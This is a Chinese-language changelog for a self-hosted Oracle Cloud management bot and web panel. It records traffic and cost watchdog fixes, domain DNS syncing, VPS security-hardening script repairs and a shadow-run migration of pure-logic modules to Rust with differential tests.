- **batch3-batch10 纯逻辑 Rust 统一入仓（影子池）**：`rust/batch3-core/`（付费标记+开机表单 16 ops，差分 69/69）、`batch4-core/`（confirm+markup 8 ops，60/60）、`batch5-core/`（keyboards/bark 5 ops，50/50）、`batch6-core/`（services 8 ops，67/67）、`batch7-core/`（cf_config+guard 标签 7 ops，60/60；validate_precheck 为新增纯决策抽象、非生产镜像）、`batch8-core/`（rescue 文案 6 ops，32/32）、`batch9-core/`（task_store+_secure_io 6 ops，48/48）、`batch10-core/`（notify 文案 6 ops，36/36）；schema_version=1 JSON stdin/stdout、stdin 1MiB 上限、错误信封各 3/3、cargo test 各 4/4、fuzz 全过，直接依赖仅 serde_json。不接执行、失败回退 Python，Python 源码同步保留。

## [3.42] - 2026-12-25

- **恢复看门狗审计附带三项（老三 fix3）**：SSH 执行恢复记录端口优先（`_PINNED_SSH_PORTS` 缓存+凭据库查记录端口，顺序记录→默认→22，IPv6 开/关透传 instance_id，设置端口同步钉缓存，自定义端口存量机器不再连不上）；恢复 `command_sent` 防重发守卫（命令已发出后读结果失败不再换端口/认证重发，非幂等命令不重复执行）；`scripts/vps_security_guard.sh` 恢复可执行位 755（cron 直接执行不再权限拒绝）。新增单测 11 例，连前两批共 50/50 通过。

## [3.41] - 2026-12-25

- **补英文 README 缺项**：`md/en/README.md` 补项目结构（Project structure，含 rust/）、License 著作权保留全文、MCP 服务器可信本地/profile 固定/角色校验说明、收信邮箱（cloudflare_temp_email Worker、随机地址、验证码识别、菜单 53、Bark/TG 通知）；中文 README 项目结构同步补 rust/ 一行；CHANGELOG 双语头部新增本条。纯文档，不改代码、不部署。

## [3.40] - 2026-12-25

- **邮件清洗纯逻辑 Rust 入仓（影子池）**：老五交付 `rust/mail-core/`（验证码提取/邮件清洗/域名归一等纯逻辑，schema_version=1 JSON stdin/stdout），独立复验差分 59/59（56 夹具+3 信封）、cargo test 4/4；不接执行、不部署，失败回退 Python，Python 源码同步保留。

## [3.39] - 2026-12-25

- **修看门狗状态误报第二批（审计③④）**：host=None 分支 label/label_zh 统一并拼未探测原因与上次状态日期、无记录明确无法实时探测、响应新增 `probe_error`；未知/空 state 不再冒充无记录（未知真值原样透出）；探测回写 CAS（`expected_updated_at`+`probe_writeback`，探测期间状态被更新/installing 中跳过回写、详情显示最新记录并标注未回写，无变化不落盘）；状态文件损坏可区分（`status_file_error()`、日志带路径，写时先备份 `.corrupt-<时间>` 再重建，不再静默覆盖全部记录）；IP 复用兜底（新实例拿到旧 IP 不继承旧机状态，纯 IP 查询不受影响）；探测异常宽捕获降级展示不再 500。新增单测 20 例，连第一批共 39/39 通过。

## [3.38] - 2026-12-25

- **修看门狗状态误报（审计①②）**：详情探针先校验退出码与 `SCRIPT=` 关键键，空/截断输出按探测失败处理、不回写覆盖已有记录；回写 state 按探针细粒度（未安装 `not_installed`/篡改 `tampered`/熔断 `tripped`/限速 `limited`，不再压扁成 failed/enabled 掩盖异常），卡片新增四态双语文案；回写保留原 action、失败打日志；回写后用新记录重算详情 labels 与卡片一致；探测失败回写 `last_probe_error/at`（不动 state），卡片加「最近探测失败：日期」后缀，详情失败标签带上次状态日期，响应新增 `probe_error` 字段。新增单测 19 例。

## [3.37] - 2026-12-25

- **一键安装默认 Rust**：install.sh 默认 `MBOT_RUNTIME=rust` 构建 Rust 纯逻辑模块到 `rust-bin/`，cargo 缺失尝试 apt 安装，构建失败回退 Python 不中断；`MBOT_RUNTIME=python` 走备用路径。Python 源码同步保留，执行层迁移完成前仍承载 Web/TG/OCI。

## [3.36] - 2026-12-25

- **修安全加固漏装 CrowdSec**：dd_security.sh 新增 ensure_crowdsec，缺失时装官方源 crowdsec+crowdsec-firewall-bouncer 并启用，失败记失败清单报警；vps_security_guard.sh 新增 check_crowdsec，缺失/未运行 Bark 报警（自动重启一次）。
- **修面板看门狗误报未检测**：存量机器无自动安装记录时明确显示原因；详情实时探测成功回写状态记录，卡片下次显示真实状态；探测失败显示上次状态+原因。

- **修 dd_security UFW 段误杀**：无多余规则时 grep -v 返回 1 被 pipefail+set -e 误杀且无失败标记；管道兜底 + EXIT trap 保证失败必写 dd-security.failed。

## [3.35] - 2026-12-25

- **面板新增 TextVerified 接码入口**：收信邮箱页新增接码平台卡片（链接 https://www.textverified.com/ ），侧边栏网络工具同步加外链；个人余额备注走部署机环境变量 `MBOT_TEXTVERIFIED_NOTE` 显示，公开仓不含个人数据。

## [3.34] - 2026-12-25

- **Rust watchdog-logic 模块入仓（影子运行，批量统一上传）**：`rust/watchdog-logic/` 新增看门狗判定纯逻辑（9 ops：parse_bark_url、bark_settings_for_install、validate_watchdog_settings、parse_probe_output、guard_status_label、parse_extracted_keys、status_labels、should_notify_failure、evaluate_probe；源 tgbot/watchdog.py + tgbot/watchdog_auto.py）；std-only 零第三方依赖，stdin 1MiB 上限、失败退出码 2 回退 Python，本机 cargo test 5/5、clippy -D warnings 干净、差分 50/50 独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.33] - 2026-12-25

- **Rust dns-plan 模块入仓（影子运行）**：`rust/dns-plan/` 新增 DNS 记录变更决策纯逻辑（create/update/noop/deny，A/AAAA/CNAME/TXT/MX 校验与规范化比对、TTL 1 或 60-86400、apex CNAME 拒、protected 记录拒改、主机名大小写/尾点规范化）；std-only 零第三方依赖零 I/O，入仓前补 SPEC/差分报告/相对路径差分脚本与 clippy too_many_arguments 修复，本机 cargo test 15/15、clippy -D warnings 干净、差分 403/403 独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.32] - 2026-12-25

- **Rust plan 模块入仓（影子运行）**：`rust/plan/` 新增区域开机计划/预设校验纯逻辑（get_region_plan 双键查、missing_plan_keys、merge_region_plan 手工优先、apply_deploy_defaults 合并、pick_subnet、discovered_plan 选择核心、discovery TTL 3600/300、validate_form 字段全集、resolve_image_id 无 cli 分支、resolve_delay、预设增删改与 form_from_preset；源 tgbot/config.py + tgbot/boot_form.py + tgbot/handlers_extra.py，不碰 OCI/文件/时钟，夹具只用合成数据）；std-only，唯一依赖同仓 mbot-pure，本机 cargo test 2/2、clippy -D warnings 干净、差分 100/100 独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.31] - 2026-12-25

- **Rust ip-plan 模块入仓（影子运行）**：`rust/ip-plan/` 新增 CIDR 子网规划纯逻辑（RFC1918 VCN 校验 prefix 16-28、已有子网越界/重叠/host-bits 拒绝、最低对齐空闲子网 first-fit 分配至 /30、IPv4 only、前导零拒绝）；std-only 零第三方依赖零 I/O，本机 cargo test 12/12、clippy -D warnings 干净、差分 306/306 独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.30] - 2026-12-25

- **Rust hostinfo 新增 cpu_error_labels op（影子运行）**：老四 host-info 交付核查——short_distro_name/parse_os_version/parse_cpu_model 与已入仓 `rust/hostinfo/` 重复未收，仅新增 `cpu_error_labels`（CPU 检测失败双语 label，源 tgbot/cpu_model.py）并入现有模块加 op，参考实现与差分同步补 4 例，本机 clippy -D warnings 干净、差分 62/62 独立复验全过。未接执行、未部署。

## [3.29] - 2026-12-25

- **Rust i18n 模块入仓（影子运行）**：`rust/i18n/` 新增文案查找/回退/占位符格式化纯逻辑（normalize_lang、lookup lang→中文回退、format_text {name}/{name:.Nf}/{{}}、t 缺键→key 失败→原文、menu_item_label；STRINGS 533 键生成表，源 tgbot/i18n.py，不抽文件加载/发送）；std-only 零第三方依赖零 I/O，本机 cargo test 2/2、clippy -D warnings 干净、差分 52/52 独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.27] - 2026-12-25

- **Rust scheduler-decision 模块入仓（影子运行）**：`rust/scheduler-decision/` 新增定时任务 run/wait/skip 纯逻辑（启用开关、本地窗口 [start,end) 不跨夜、时区偏移、每日上限次日零点重置、补跑宽限、最小间隔、首次运行、时钟偏移 300s 护栏；判定顺序 invalid→disabled→daily_cap→outside_window→first_run→not_due→min_gap→missed_beyond_grace→due/catch_up）；std-only 零第三方依赖零 I/O 不读系统时间，入仓前补 SPEC/差分报告/相对路径差分脚本、i64 饱和算术防溢出与 clippy 修复，本机 cargo test 2/2、clippy -D warnings 干净、差分 65/65 独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.26] - 2026-12-25

- **Rust ssh-trust 模块入仓（影子运行）**：`rust/ssh-trust/` 新增 SSH host key 钉住/比对与公钥校验纯逻辑（pin_check 按 (host,port) 分开钉、expected 优先、first_pin/pinned_changed 拒绝、drop_pin 只清精确端口、require_pinned_env 开关、validate_public_key 类型白名单+base64 严格校验防 shell 注入、format_fingerprint；源 oci/dd_init.py）；std-only 零第三方依赖零 I/O，入仓前补 stdin 1MiB 上限与 clippy 两处修复，本机 cargo test 7/7、clippy -D warnings 干净、差分 58/58（50 决策+8 错误）独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.25] - 2026-12-25

- **Rust tgroute 模块入仓（影子运行）**：`rust/tgroute/` 新增 TG 菜单路由/回调解析纯逻辑（route_callback 按 bot.py 注册顺序首匹配 87 条路由只返回 handler 名、parse/tail_index/64 字节校验、ORACLE_MENU 54 项编号 13 缺席不重排、分页 22）；源自老四 rust-modules 统一标准包，其余 dd/version/logparse/instance 已在 rust/mbot-pure 核对不重复。std-only 零第三方依赖零 I/O，本机 cargo test 2/2、clippy -D warnings 干净、差分 fixture 145 例对公开版 Python 重生成逐字节一致独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.24] - 2026-12-25

- **Rust quota-guard 模块入仓（影子运行）**：`rust/quota-guard/` 新增免费额度配额准入纯逻辑（allow/warn_allow/deny，>=750‰ approaching、>=900‰ near，invalid/empty/quota_exceeded_ocpu|memory|volume，输出 max_permille 与三路 headroom）；与已有 quota-logic（OCI 专用 usage/can_launch 8 ops）互补不重复——本模块为通用三资源准入判定。std-only 零第三方依赖零 I/O，入仓前修 i64 溢出（i128 计算+saturating headroom）与 clippy too_many_arguments，本机 cargo test 4/4、clippy -D warnings 干净、差分 33/33 独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.23] - 2026-12-25

- **Rust instance-state 模块入仓（影子运行）**：`rust/instance-state/` 新增实例生命周期状态机守卫纯逻辑（protected terminate 恒拒、protected stop/restart 需确认、terminate 需确认、failed 先 reset、busy/terminal/unknown 拒、幂等 noop、starting stop 需 force）；std-only 零第三方依赖零 I/O，入仓前补单测/SPEC/差分脚本，本机 cargo test 5/5、clippy -D warnings 干净、差分 43/43 独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.22] - 2026-12-25

- **Rust auth-guard 模块入仓（影子运行）**：`rust/auth-guard/` 新增登录/reauth 双维锁定与会话有效性纯逻辑（用户名+IP 双维、5 次锁 1 分钟翻倍封顶 30 分钟、锁定中不计数、到期瞬间恢复、login 成功保留 IP 维/reauth 清双维、会话过期/改密版本失效删除且过期判定优先、TTL 12h/30d；入参只传 token_present，密码/token 原文永不进模块）；std-only 零第三方依赖，JSON stdin/stdout schema_version=1，错误 exit 2 由 Python 回退。入仓前补 stdin 1MiB 上限，本机 cargo build/clippy -D warnings 干净、cargo test 8/8、差分 53/53（46 决策+7 错误）独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.21] - 2026-12-25

- **Rust notification-decision 模块入仓（影子运行）**：`rust/notification-decision/` 新增通知决策纯逻辑（Bark/TG 通道资格独立判定、触发开关、去重 5s、冷却 60s、小时 10/日 30 限流、24h 触发冷却可选；入参只传 token_present/url_present/key_len，密钥永不进模块）；std-only 零第三方依赖，JSON stdin/stdout schema_version=1，错误 exit 2 由 Python 回退。入仓前补 stdin 1MiB 上限，本机 cargo build/clippy -D warnings 干净、cargo test 6/6、差分 50/50（42 决策+8 错误）独立复验全过。统一判定顺序与各事件 policy 待接入时确认，不发送、未接执行、未部署，Python 仍是线上路径。

## [3.20] - 2026-12-25

- **Rust backup-retention 模块入仓（影子运行）**：`rust/backup-retention/` 新增备份/快照保留清理纯逻辑（免费限 5、TERMINATED/TERMINATING 不计、满+FULL 删最早候选、满+INCREMENTAL 拒删防断链、付费不限，keep_latest/max_age 清理候选为默认关扩展、护栏 protect/最新永不候选/增量链风险阻断）；std-only 零第三方依赖，JSON stdin/stdout schema_version=1，错误 exit 2 由 Python 回退。入仓前修 clippy map_or 4 处、补 stdin 1MiB 上限，本机 cargo build/clippy -D warnings 干净、cargo test 5/5、差分 45/45（38 决策+7 错误）独立复验全过。不执行删除、未接执行、未部署，Python 仍是线上路径。

## [3.19] - 2026-12-25

- **Rust firewall-rules 模块入仓（影子运行）**：`rust/firewall-rules/` 新增防火墙规则文本生成纯逻辑（UFW/安全列表规则 dict、describe、shared_warning，对 oci/firewall.py 差分）；std-only 零第三方依赖，JSON stdin/stdout schema_version=1，错误 exit 2 由 Python 回退。入仓前补 stdin 1MiB 上限、差分脚本改相对路径，本机 cargo build/clippy -D warnings 干净、cargo test 4/4、差分 36/36 独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.18] - 2026-12-25

- **Rust dd-decision-core 模块入仓（影子运行）**：`rust/dd-decision-core/` 新增 DD 重装决策纯逻辑（保护目标拒绝、Debian 13 镜像/架构、分区规划、安装器体积下限、超时阶段判定）；std-only 零第三方依赖，JSON stdin/stdout schema_version=1，stdin 1MiB 上限、解析错误 exit 2 由 Python 回退。入仓前删除 fmt_num 死代码，本机 cargo build/clippy -D warnings 干净、差分 48/48 独立复验全过。未接执行、未部署，Python 仍是线上路径。

## [3.17] - 2026-12-25

- **Rust capacity-retry 模块入仓（影子运行）**：`rust/capacity-retry/` 新增抢机决策纯逻辑（容量重试 25±5s、429 退避 60→600、额度瞬态重试上限 3、循环上限判定、规格选择与额度检查清单，对 oci/grabber.py + oci/quota.py 差分）；std-only 零第三方依赖，JSON stdin/stdout schema_version=1，解析错误 exit 2 由 Python 回退。合并时核对规格包 grabber.py 与公开版差异：规格包默认上限 1440 次/12 小时，公开版默认无限（RUN_MAX_* = 0），已对齐公开版（absent/null/0/负数=无限，正数才设上限）并重跑差分 70/70（60 决策+10 错误）、cargo test 7/7；quota.py 规格与公开版逐字节一致。未接执行、未部署，Python 仍是线上路径。

## [3.16] - 2026-12-25

- **Rust 实例命名/规格解析入仓（影子运行）**：`rust/mbot-pure/src/instance.rs` 新增实例纯逻辑（resolve_shape/arch/spec、validate_shape_name、parse_custom、generate/uniquify/validate_display_name、image_arch_from_name、normalize_shape、A1 单实例上限、shape_config_needed、validate_resize，对 tgbot/boot_form.py、oci/quota.py、oci/instance.py、handlers_extra 差分 64/64）；std-only 零第三方依赖，本机 cargo build/clippy -D warnings 与差分 fixture 对公开版 Python 原文重生成逐行一致、cargo test 8/8 独立复验全过。已知差异：parse_custom 拒绝 Python int() 下划线写法；其他形状命名时间戳由调用方传入。未接执行、未部署，Python 仍是线上路径。

## [3.15] - 2026-12-25

- **Rust config-core 模块入仓（影子运行）**：`rust/config-core/` 新增 M_bot_config.conf 解析/校验纯逻辑（parse 与 load_config 同形、validate 结构化 issues 不回显凭据值）；std-only 零第三方依赖，JSON stdin/stdout schema_version=1，错误 exit 2 由 Python 回退。本机独立复验：cargo build/clippy -D warnings 干净、cargo test 7/7、差分 46/46（42 解析+4 错误），并对公开版 mbot_config.py load_config 原文实测 42/42。已知偏差两条可接受：chat_id 超 i64 留字符串（合法 chat_id 不受影响）、行分割只认 \n/\r\n（Python splitlines 还认 \r/\v/\f，正常 conf 无此情况）。未接执行、未部署，Python 仍是线上路径。

## [3.14] - 2026-12-25

- **部署层加固核实（外部建议逐项核对）**：面板本就只绑 127.0.0.1:9527 经 nginx 反代、MCP 为 stdio 无监听、TFTP 只读+来源白名单、无 shell=True/eval/exec、外联均为已知服务（Bark/Telegram/Cloudflare/GitHub/镜像源等），以上为误报/不适用；真实缺口一处已修：install.sh 写 env 文件与明文管理员密码文件原为先写后 chmod 600，存在默认 umask 宽权限窗口，现改为 `install -m 600` 预创建后再写入，tgbot/web 数据目录收紧为 700。明文管理员密码文件保留（600、仅生成密码时写、/raninfo 重置走 24 小时阅后即焚），哈希已存 env，删文件不影响登录，建议保存后手动删除。

## [3.13] - 2026-12-25

- **Rust 额度/成本熔断决策核入仓（影子运行）**：`rust/cost-guard-logic/` 新增 P0-1 纯决策模块（10 ops，schema_version=1 JSON stdin/stdout，reason/reason_en 逐字，失败非零退出）；直接依赖仅 serde_json 1.0.157（MIT OR Apache-2.0，传递依赖逐项核 crates.io 官方版本与 License，见模块 DEPENDENCIES.md），其余 std，无网络/文件/环境/系统时间调用。本机 cargo build/clippy -D warnings 与差分独立复验：夹具 32/32、错误信封 3/3、随机 fuzz 3000/3000。附 SCHEMA.md、fixtures 与 CI workflow（rust-cost-guard）。未接执行、未部署，Python 仍是线上路径。至此 P0 纯逻辑模块齐。

## [3.12] - 2026-12-25

- **Rust 流量熔断模块入仓（影子运行）**：`rust/traffic-guard/` 新增流量熔断纯决策模块（check_traffic + _safe_rate_limit，对 scripts/oracle_traffic_guard.py 差分 45/45、cargo test 6/6）；std-only 零第三方依赖，JSON stdin/stdout schema_version=1，解析失败 exit 2 由 Python 回退；本机 cargo build/clippy 与差分独立复验全过，未接执行、未部署，Python 仍是线上路径。额度/成本熔断（P0-1）进行中。

## [3.11] - 2026-12-25

- **Rust 影子模块补齐五包**：`rust/` 新增 vlog-logic（版本/日志，差分 26/26）、cpu-logic（CPU 策略，39/39）、quota-logic（额度判定 8 ops，41/41）、billing-logic（账单解析 20 ops，56/56）、monitoring-logic（监控判定 37 ops，76/76）；全部 std-only 零第三方依赖，本机 cargo build/clippy 与差分独立复验全过，未接执行、未部署，Python 仍是线上路径。流量熔断、额度/成本熔断进行中。

## [3.10] - 2026-12-25

- **Rust 迁移源码入仓（影子运行）**：仓库新增 `rust/` 目录，与 Python 源代码同仓保留纯逻辑模块的 Rust 源码——fw-logic（防火墙 diff/SSH 端口候选/配置校验，差分 39/39）、hostinfo（主机信息解析，差分 58/58）、mbot-pure（DD 脚本生成/版本比较/日志解析，cargo test 6/6）；全部 std-only 零第三方依赖，未接执行、未部署，Python 仍是线上路径。版本/日志、CPU、额度、账单、监控等已验收模块待补入（见 rust/README.md 清单）。

## [3.9] - 2026-12-24

- **邮件历史集成（菜单 53 / Web 收信邮箱页）**：按域名选择、子邮箱列表与手输地址查看历史邮件，标题列表分页加载，点开看正文全文（服务端扫描定位单封详情端点）；域名过滤大小写归一化，HTML 正文净化补 parser.close() 刷尾部缓冲。

## [3.8] - 2026-12-24

- **安全加固脚本全量修复（19 项）**：dd_security 写 20auto-upgrades 使自动升级真正运行、装包成功后才改 SSH 端口、注释多余 Port 行并处理 ssh.socket、UFW 默认拒绝入站并清理旧放行规则、fail2ban banaction 按 UFW active 选、失败项如实汇总并写 failed 标记、sysctl 改写 sysctl.d/99-mbot.conf、nginx/xray cron 只为已传文件写、crontab 精确路径删除。vps_security_guard：Bark 推送成功才进冷却/去重、外层 JSON 不再带明文 title/body、sig 含内容哈希与公钥指纹、删除型持久化不自动采纳且只更新变化基线、CPU 间隔采样+exe 路径核验+候选扩到 50、未知 systemd 二进制判可疑、flock 防并发+基线原子写、挖矿连接只认出站临时端口、systemd 基线剥离易变字段、cron.d 含符号链接与空格路径、环境行模板、rkhunter 失败不报假干净、报警失败退出码非 0。

## [3.7] - 2026-12-22

- **修复创建实例页开关遮挡文字**：pages-extra.css 的 `.form-row label{display:block}` 特异性高于裸 `.switch`，把开关 label 的 inline-flex 压成 block、轨道塌陷，只剩圆钮压在标签文字上（IPv6/root 登录/DD重装/安装安全加固/关闭密码登录 5 个开关全中招）。base.css 改 `label.switch` 提升特异性，`.switch-track` 加 `display:inline-block` 双保险，375px 窄屏验证五开关完整可见。

## [3.6] - 2026-12-22

- **域名功能安全审计修复（GPT+Gemini 双审核实）**：解绑删除前服务端回查 Zone/记录归属、严格 A 记录、name/content 与预期一致（CAS）才删，Web 与 Telegram 共用 safe_unbind；解绑接口与绑定/一览同一 profile 授权入口；子域名严格 label 校验（禁下划线/首尾连字符、IDNA）；实例卡片域名链接严格主机名正则；域名查询缓存按 profile 隔离+代号防旧数据回填，绑定一览响应 Cache-Control: no-store；instance_id/zone_id 格式校验，域名同步 old_ip 与当前 IP 相同直接拒绝。

## [3.5] - 2026-12-22

- **实例卡片域名行**：Web 实例卡片公网 IP 正下方新增「域名」行，已绑定域名全列（可点开/复制），未绑定显示「未绑定」+「绑定域名」入口跳顶层域名页预选该实例，查不到明确显示未知不假装未绑定；数据复用域名一览后端批量异步拉取，不堵列表加载。Telegram 实例详情同步在公网 IP 下显示域名行，未绑定提示点下方🌐绑定域名。

## [3.4] - 2026-12-22

- **安全防护安装支持守护密钥认证**：真机验证发现关了密码登录的机器面板密码 SSH 连不上；安装连接改为守护密钥优先、root 密码回落，无密码也可装。

## [3.3] - 2026-12-22

- **域名挪到顶层**：Web 主导航新增「域名」页、Telegram 新增菜单 55「域名」，一眼看清每台实例绑定了什么域名（未绑定/未知明确区分），可在此新增/修改/解绑；实例详情原绑定弹窗移除，按钮改为跳转顶层域名页。
- **安全防护单独安装入口（顶层）**：Web 面板主导航新增「安全防护」页（防火墙旁），Telegram 机器人新增菜单 54「安全防护」。已运行机器可单独一键安装/重装安全防护（推送 vps_security_guard/dd_security 及配套脚本、装 cron、刷新持久化基线、核查 done 标记），不再只能靠 DD 时勾选。执行前二次确认，受保护机器醒目警告；SSH 端口保持当前连接端口不变；主机密钥未确认/变更一律拒绝；失败明确报错不假成功。

## [3.2] - 2026-12-22

- **安全守护持久化误报修复**：`vps_security_guard.sh` 白名单模板补自有工具（oracle_traffic_ultimate.py、crowdsec-batch-enroll.sh、traffic-report.sh、acme.sh 引号 cron 行、coraza/sysstat cron.d 行、mail_forwarder 2>> 日志）与系统服务精确二进制路径；systemd adoptable 判定提取 ExecStart 的 `path=`；已有服务内容变化时旧行不再被误判为安全服务被移除。真新增未知 cron/服务仍告警。

## [3.1] - 2026-12-20

- **流量限速失败也 Bark 通知**：`apply_rate_limit` 的 tc 执行失败时不再静默 return，先发加密 Bark 告警（IP、原因、tc 错误、未限速状态），避免降速失败主人无感知。Bark 配置文件 `/root/.traffic_guard_bark`（600）丢失时通知会跳过，安装/巡检须确保其存在。

## [3.0] - 2026-12-14

版本格式变更：自本版起版本号小数点后留一位（v3.0 承接 v2.43.34，数值大于旧版，自动更新比较不受影响；后续 v3.1、v3.2 递增）。z 原定 patch 顺延并入 v3.1。

- **抢机默认无限时长**：去掉 12 小时总时长上限与 1440 次尝试上限，默认无限抢（有人半年都开不出来）；显式传正数上限仍可配置，0/None 表示不限。

## [2.43.34] - 2026-12-14

本版是修订版（修订号 +1）：修 2026-12-14 安全测试 3 个低危（图形验证码按主人决定不开）。注：z 原定 patch 顺延为 v2.43.35。

- **版本号不泄漏**：静态资源缓存键由 `?v=版本号` 改为内容哈希 `asset_version`，未登录页不再暴露版本。
- **X-Frame-Options 双头**：应用层独家 DENY；install.sh 更新时自动清理旧 nginx vhost 里重复的 X-Frame-Options/X-Content-Type-Options/Referrer-Policy 并 reload。
- **CSP 收紧**：xterm.js/xterm-addon-fit/xterm.css 自托管到 web/static vendor 目录，CSP 去掉 cdn.jsdelivr.net；内联 `<style>` 块外联 pages-extra.css，style-src 只放 'self'，行内 style 属性保留 style-src-attr 'unsafe-inline'（300+ 处，待前端重构）。统计（Clarity/Matomo）按配置保留。
- **升版到 v2.43.34**：VERSION、README 双语、MBOT_PINNED_TAG 同步。

## [2.43.33] - 2026-12-12

本版是修订版（修订号 +1）：修流量看门狗 Bark 加密推送编码冲突。注：z 原定 patch 顺延为 v2.43.34。

- **Bark 编码修复**：`send_bark_notification` 的 curl 调用同时传 `text=True` 与 `input=payload.encode()`，subprocess 对 bytes 调 `.encode()` 抛 AttributeError，熔断/限速/状态通知实际发不出却可能误报；改传 `input=payload` 字符串。
- **测试**：Bark 回归断言 curl 的 input 必须为 str 且 text=True。
- **升版到 v2.43.33**：VERSION、README 双语、MBOT_PINNED_TAG 同步。

## [2.43.32] - 2026-12-12

本版是修订版（修订号 +1）：修流量看门狗预设保存后刷新回默认。注：z 原定 patch 顺延为 v2.43.33。

- **预设持久化**：配置归一化此前剥掉 `presets` 字段，面板改预设保存后响应与刷新都回默认档位；现预设随租户配置往返保存。
- **预设交互**：去掉每行「应用」按钮，点选整行或改阈值/模式即填充当前设置。
- **升版到 v2.43.32**：VERSION、README 双语、MBOT_PINNED_TAG 同步，静态资源缓存键随版本更新。
- **测试**：新增预设保存/回读往返与无应用按钮断言。

## [2.43.31] - 2026-12-12

本版是修订版（修订号 +1）：流量看门狗可自己设置。注：z 原定 patch 顺延为 v2.43.32。

- **自由设置**：阈值任意填（小数亦可，机器人支持 350/350GB/1.5TB 写法）、模式三选一自选、实例范围逐台勾选（空选 = 全部实例）；等级预设只是快捷填充，不锁定，填完可任意改。
- **面板**：阈值输入 step=any 并注明可任意填；每台实例状态表加「范围内」勾选列，与 OCID 文本框双向同步（全选 = 全部）；保存后回显实际保存的开关/阈值/模式/范围并刷新状态表。
- **机器人菜单 37**：新增「自定义阈值」文字输入、「实例范围」逐台勾选键盘；动作改为显式三按钮（仅通知/阻断断网/限速200K），旧循环回调兼容。
- **租户切换**：看门狗页加租户下拉（三账号），每租户实例状态与设置独立显示/保存（配置按 profile 分存，旧顶层格式兼容默认租户）；机器人菜单 37 按当前租户读写，触发检查逐租户独立跑。
- **一键设置**：面板与机器人均可一键应用到全部租户/全部实例（阈值/模式/通知逐台下发单机脚本并重建自愈基线，单机脚本新增仅通知模式），结果逐台回报成功/失败，单台失败不中断其余。
- **升版到 v2.43.31**：VERSION、README 双语、MBOT_PINNED_TAG 三处同步。
- **测试**：新增自定义阈值解析/回显、机器人自定义与范围按钮、面板不锁定断言；监控相关 180 项通过。

## [2.43.30] - 2026-12-12

本版是修订版（修订号 +1）：流量看门狗补等级预设与提示。注：z 原定 patch 顺延为 v2.43.31。

- **等级预设**：面板与机器人菜单 37 共用四档预设：200GB 日常提醒（推荐，仅通知）、1TB 轻度使用（仅通知）、5TB 半程预警（建议限速）、9TB 封顶保护（推荐阻断）。面板点选自动填阈值与推荐模式并高亮当前档，机器人按钮显示等级名、菜单正文逐档说明。
- **额度与后果提示**：写明 Oracle 永久免费出站额度 10TB/月、9TB 封顶留约 1TB 余量；三种超阈值模式分别提示后果（仅通知不影响业务、阻断断网保留 SSH、限速约 200KB/s 业务变慢），面板随模式切换动态显示，中英双语。
- **每台实例状态**：设置页新增每台实例看门狗状态表（状态/模式/单机阈值/本月用量），逐台走与实例详情同一 `/api/instances/{id}/watchdog` 探针；探针新增单机 MONTHLY_LIMIT_GB 与 vnstat 本月出站用量。顶部汇总全局开关与单机已开启台数，分别如实显示，不再只看全局开关误判未开启。
- **升版到 v2.43.30**：VERSION、README 双语、MBOT_PINNED_TAG 三处同步。
- **测试**：新增等级预设共用定义与面板/机器人提示断言，更新预设与菜单按钮断言。

## [2.43.29] - 2026-12-12

本版是修订版（修订号 +1）：成本熔断页面排版整理 + 保护名单只读展示。注：z 原定 v2.43.29 的 patch 顺延为 v2.43.30。

- **成本熔断分组卡片**：此前控件散在一个 auto-fit 网格里，标签截断、阈值行错位。现拆成五组卡片（开关与频率、触发动作、止损深度、月度阈值、保护名单），三列响应式网格（980px 两列、720px 单列），标签在控件上方全宽显示、长文案自动换行不截断，下拉与输入框全宽对齐。
- **保护名单只读展示**：服务端环境变量保护的主力机此前只报个数，现于保护名单组内以只读芯片显示名称与 IP（名称按凭据库匹配，不解密密码），与可编辑名单明确区分、不可在此修改；接口新增 `env_protected` 字段，`env_protected_count` 保留兼容。
- **升版到 v2.43.29**：VERSION、README 双语、MBOT_PINNED_TAG 三处同步。
- **测试**：新增 test_cost_guard_layout（分组卡片、响应式断点、控件 id 唯一、i18n 分组文案、env 保护名单展示形状与前端芯片）。

## [2.43.29] - 2026-12-12

本版是修订版（修订号 +1）：云监控规则页改为流量看门狗设置页，去掉自动关机冲突入口。注：z 原定 patch 顺延为 v2.43.30。

- **流量看门狗设置页**：面板入口与页面由“云监控规则”改为“流量看门狗”，设置阈值、超阈值模式（仅通知 / 阻断断网保留 SSH / 限速 200K）、触发通知开关、实例范围（留空 = 全部实例）；与机器人菜单 37 共用同一配置，机器人菜单同步改名并加通知开关、显示范围。
- **去掉自动关机冲突**：此前云监控自动关机与流量看门狗同查本月流量、各自触发，同一实例可能被阻断又被关机。现自动关机规则下线：页面入口移除、新建拒绝、存量规则不展示不评估，流量超限只由看门狗处理，不关机、不删实例、不丢容量。停机通知保留。
- **范围与通知生效**：流量统计与阻断/限速只作用于范围内实例；通知关闭时阻断/限速照常执行、只不发消息。
- **升版到 v2.43.29**：VERSION、README 双语、MBOT_PINNED_TAG 三处同步。
- **测试**：新增 test_traffic_watchdog_settings（默认通知/范围、范围去重、自动关机拒绝且不评估、页面为看门狗设置），更新监控相关断言。

## [2.43.28] - 2026-12-12

本版是修订版（修订号 +1）：换 IP 后绑定域名自动同步 + 卡片系统版本一致性修复。注：z 原定 v2.43.28 的 patch 顺延为 v2.43.29。

- **换 IP 自动同步绑定域名**：此前绑定域名只建 A 记录、不存绑定关系，换 IP 后域名仍指向已释放的旧 IP。现网页换 IP、机器人换 IP、GFW 自动换 IP 成功后，自动扫描所有 Cloudflare Zone 中指向旧 IP 的 A 记录并更新到新 IP，保留橙云（proxied）与 TTL；单条失败自动重试 3 次，仍失败明确报错（网页 toast + 重试确认、机器人结果消息 + 重试按钮、GFW 通知写明），重试接口 `POST /api/instances/{id}/sync-domain-dns` 幂等可重复调用。未配置 Cloudflare 时不误报。绑定域名覆盖已有记录时同样保留橙云/TTL（此前会清掉橙云）。
